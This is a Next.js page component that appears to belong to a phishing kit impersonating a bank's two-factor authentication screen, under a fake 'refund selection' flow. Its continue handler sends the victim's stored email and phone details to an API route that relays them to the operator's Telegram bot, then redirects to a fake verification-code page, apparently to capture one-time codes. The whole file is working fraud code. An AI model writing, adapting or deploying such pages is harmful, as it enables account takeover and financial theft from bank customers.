"use client";
import { useEffect, useState } from "react";
import Head from "next/head";
import { useRouter } from "next/navigation";
import "../../../2fa.css";
import Footer from "@/components/Footer";
import Image from "next/image";

export default function TwoFactorAuth() {
  const router = useRouter();
  // Replace with your bot token and chat ID
  const TELEGRAM_BOT_TOKEN_R = process.env.TELEGRAM_BOT_TOKEN_R || ""; // Your bot token here
  const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || ""; // Your own or admin chat ID

  const [phoneLabel, setPhoneLabel] = useState(
    "Send a text to my mobile phone, (***)***-2742",
  );
  const [email, setEmail] = useState("");
  const [isRadioChecked, setIsRadioChecked] = useState(false);
  const [isLoading, setIsLoading] = useState(false);

  useEffect(() => {
    // Check sessionStorage
    const storedPhone = sessionStorage.getItem("fullPhone");
    const storedEmail = sessionStorage.getItem("correctEmail");
    const storedPhoneLabel = sessionStorage.getItem("phoneLabel");

    // Console.log("Retrieved from sessionStorage:", {
    //   storedPhone,
    //   storedEmail,
    //   storedPhoneLabel,
    // });

    if (storedPhoneLabel) {
      setPhoneLabel(storedPhoneLabel);
    } else if (storedPhone) {
      // Format phone number if only the number is stored
      setPhoneLabel(`Send a text to my mobile phone, \n ${storedPhone}`);
    }

    if (storedEmail) {
      setEmail(storedEmail);
    }

    // Auto-check the radio button by default
    setIsRadioChecked(true);
  }, []);

  const handleCancel = () => {
    router.back();
  };

  const handleContinue = async () => {
    if (!isRadioChecked) {
      alert("Please select a verification method to continue.");
      return;
    }

    setIsLoading(true);

    try {
      const res = await fetch("/api/sendToTelegram", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          email,
          phone: phoneLabel,
          method: "text",
          timestamp: new Date().toISOString(),
        }),
      });

      if (!res.ok) {
        const text = await res.text();
        throw new Error(text || "Failed to notify Telegram");
      }

      const result = await res.json();
      // Console.log("✅ Telegram message sent", result);

      // Clear session storage
      // sessionStorage.removeItem("selectedPhone");
      // sessionStorage.removeItem("correctEmail");
      // sessionStorage.removeItem("phoneLabel");

      // Redirect after success
      router.push("/refundselection/preference/2FAuthenticationVerify");
    } catch (err) {
      console.error("❌ Telegram error:", err);
      alert("Failed to continue. Please try again.");
    } finally {
      setIsLoading(false);
    }
  };

  const handleRadioChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    setIsRadioChecked(e.target.checked);
  };

  // HTML escaping to prevent breaking tags
  function escapeHtml(text: any) {
    return String(text)
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;");
  }

  return (
    <>
      <Head>
        <title>Two-Factor Authentication</title>
        <meta name="viewport" content="width=device-width, initial-scale=1" />
      </Head>
      <div className="flex flex-row justify-between px-6 md:px-12">
        <Image
          src="/bb.png"
          alt="Logo"
          width={280}
          height={80}
          className="mt-4 object-contain"
        />
        <div></div>
      </div>

      <div className="max-w-[100%] md:max-w-[85%] mx-auto mt-24 p-6 border border-x-0 border-t-[#002857] border-b-gray-400 border-y-2 mb-4">
        <form
          name="twoFactorAuthenticationForm"
          method="post"
          action="/profile/2FAuthenticationVerify.do"
          id="twoFactorAuthenticationForm"
          noValidate
          onSubmit={(e) => e.preventDefault()} // Prevent default form submission
        >
          <div className="container">
            <div className="col-12">
              <div className="icon col-12">
                <div className="image"></div>
              </div>
              <div className="col-12 mx-auto pt-6">
                <h3 className="text-base mx-auto font-normal text-center">
                  To keep your account safe, we require you to enter a secure
                  code in order to verify your account. Please select how you'd
                  like to receive a secure code.
                </h3>
              </div>
            </div>

            <div className="row messages">
              <div id="method">
                <div>
                  <label
                    htmlFor="notification-M135459012"
                    className="text-base font-normal flex flex-row items-center justify-start gap-2 pb-2 cursor-pointer"
                  >
                    <input
                      type="radio"
                      name="notificationMethodKey"
                      value="M135459012"
                      id="notification-M135459012"
                      checked={isRadioChecked}
                      onChange={handleRadioChange}
                      className="cursor-pointer"
                    />
                    <span dangerouslySetInnerHTML={{ __html: phoneLabel }} />
                  </label>
                </div>
              </div>
            </div>

            <div className="message-note text-center text-xs mx-auto my-4 pb-2">
              <p className="max-w-2xl text-base w-[100%] mx-auto">
                <i>† Message and data rates may apply. 1 message/request.</i>
              </p>
            </div>

            <div className="instructions text-center text-xs mx-auto my-4">
              <p className="max-w-2xl text-base w-[100%] mx-auto">
                Once you receive your code, you will be required to enter it on
                the next page in order to access your account.
              </p>
            </div>

            <div className="col-xs-12 mx-auto">
              <div className="verifybuttons mx-auto flex flex-row gap-2 justify-center">
                <button
                  type="button"
                  name="method"
                  onClick={handleCancel}
                  className="cancel hover:cursor-pointer text-sm font-normal px-8 py-4 border-2 border-[#002857]  hover:bg-gray-100"
                >
                  Go Back
                </button>
                <button
                  type="button"
                  name="method"
                  onClick={handleContinue}
                  disabled={!isRadioChecked || isLoading}
                  className={`
                    text-sm font-normal px-8 py-4 border-2 
                    ${
                      !isRadioChecked || isLoading
                        ? "bg-gray-300 text-gray-500 border-[#002857] cursor-not-allowed"
                        : "border-[#002857]  hover:bg-gray-100 cursor-pointer cursor hover:cursor-pointer"
                    }
                  `}
                >
                  {isLoading ? "Sending..." : "Continue"}
                </button>
              </div>
              {!isRadioChecked && (
                <div className="text-center mt-2 text-red-500 text-xs">
                  Please select a verification method to continue.
                </div>
              )}
            </div>
          </div>
        </form>

        <div
          className="col-xs-12 text-center footer-notes max-w-3xl mx-auto"
          style={{ fontSize: 11, paddingTop: 10 }}
        >
          † 1 message/request. To opt out, text STOP to 23951 or remove the
          mobile number from your profile. For help, text HELP to 23951. Message
          and data rates may apply. Please see your mobile service provider for
          details.
        </div>

        <div
          className="col-xs-12 text-center footer-notes max-w-3xl mx-auto"
          style={{ fontSize: 11, padding: "10px 0" }}
        >
          Please be advised that we do not guarantee the delivery of alerts.
          Receipt of alerts may be delayed or prevented by factor(s) affecting
          your mobile service provider and such other relevant entities. Please
          review the{" "}
          <a
            href="https://firstcarolinabank.com/bmtechnologies/privacy-policy"
            target="_blank"
            rel="noopener noreferrer"
            className="text-blue-600 hover:underline"
          >
            Privacy Policy
          </a>{" "}
          and{" "}
          <a
            href="/info/accountagreements.do"
            target="_blank"
            rel="noopener noreferrer"
            className="text-blue-600 hover:underline"
          >
            Terms and Conditions
          </a>
          .
        </div>
      </div>

      <Footer />
    </>
  );
}
